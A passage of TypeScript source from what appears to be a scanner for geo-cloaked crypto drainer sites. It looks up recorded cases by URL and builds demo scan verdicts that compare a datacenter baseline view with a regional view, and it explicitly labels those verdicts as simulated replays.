    regionalRtts: buildRegionalRttMap(0),
  },
];

export const REAL_CASE_PRESETS: VantagePreset[] = REAL_CASE_RECORDS.map((c) => ({
  id: c.id,
  label: c.label,
  url: c.url,
  region: c.defaultRegion,
  tag: c.tag,
}));

export function normalizeUrlKey(rawUrl: string): string {
  return rawUrl.trim().toLowerCase().replace(/\/+$/, "");
}

export function findRealCaseByUrl(rawUrl: string): RealCaseRecord | null {
  const norm = normalizeUrlKey(rawUrl);
  if (!norm) return null;
  return (
    REAL_CASE_RECORDS.find((c) => {
      const cNorm = normalizeUrlKey(c.url);
      return norm === cNorm || norm.startsWith(`${cNorm}?`) || norm.startsWith(`${cNorm}/`);
    }) ?? null
  );
}

export function buildRealCaseScanVerdict(
  record: RealCaseRecord,
  region: VantageRegion,
  options?: { liveDns422?: boolean },
): ScanVerdict {
  const regRtt = record.regionalRtts[region] ?? CANONICAL_REGION_RTTS[region];
  const baseRtt = record.regionalRtts["US-DC"] ?? CANONICAL_REGION_RTTS["US-DC"];
  const regionMeta = CANONICAL_REGION_RTTS[region] ?? CANONICAL_REGION_RTTS["LATAM-BR"];
  const isDns422 = Boolean(options?.liveDns422);

  return {
    targetUrl: record.url,
    verdict: record.isMalicious ? "CLOAKED_DRAINER" : "CLEAN_CONSISTENT",
    cloakingDelta: record.cloakingDelta,
    confidence: record.confidence,
    consensusSlash24Count: record.consensusSlash24Count,
    evidenceHash: record.evidenceHash,
    challengeNonce: record.challengeNonce,
    registryTxHash: "",
    cached: false,
    strippedParams: [],
    creditsRemaining: null,
    metering: null,
    registryCommitment: {
      domainHash: record.domainHash,
      reportId: record.reportId,
      evidenceHash: record.evidenceHash,
      cloakingDeltaBps: Math.round(record.cloakingDelta * 10000),
      targetRegion: region,
      isFlagged: record.isMalicious,
    },
    stateDiff: record.stateDiff,
    deterministicSim: record.deterministicSim,
    judgeUx: record.judgeUx,
    zkTlsWitness: {
      ...record.zkTlsWitness,
      witnessRegion: region,
      residentialAsn: regionMeta.asnLabel,
      pbqcRttMs: regionMeta.pbqcLocalMs,
    },
    probeSource: isDns422 ? "verified_case_replay_422" : "synthetic_demo_replay",
    executionMode: isDns422 ? "verified_case_replay_422" : "verified_snapshot",
    isSimulated: true,
    verdictDisclaimer: isDns422
      ? "VERIFIED_CASE_REPLAY_LIVE_DNS_422"
      : "SYNTHETIC_DEMO_REPLAY",
    mode: "demo",
    checkedAt: new Date().toISOString(),
    baseline: {
      profile: "Profile A: Validator Baseline",
      region: "US-DC",
      asnTier: "datacenter",
      asnLabel: baseRtt.asnLabel,
      httpStatus: 200,
      statusLabel: record.isMalicious ? "Clean 200 (Decoy Surface)" : "Clean 200 OK",
      latencyMs: baseRtt.rttMs,
      domHash: record.baselineDomHash,
      pageTitle: record.baselineTitle,
      walletMocked: false,
      renderedSummary: record.baselineSummary,
      domSnippet: record.baselineDomSnippet,
      selectors: [],
    },
    regional: {
      profile: "Profile B + C: Geo-Miner Vantage",
      region,
      asnTier: regRtt.asnTier === "datacenter" ? "datacenter" : "residential",
      asnLabel: regRtt.asnLabel,
      httpStatus: 200,
      statusLabel: record.isMalicious
        ? "Geo-Cloaked Drainer Detected"
        : "Clean 200 OK (Consistent)",
      latencyMs: regRtt.rttMs,
      domHash: record.regionalDomHash,
      pageTitle: record.regionalTitle,
      walletMocked: false,
      renderedSummary: record.regionalSummary,
      domSnippet: record.regionalDomSnippet,
      selectors: record.selectors,
    },
  };
}
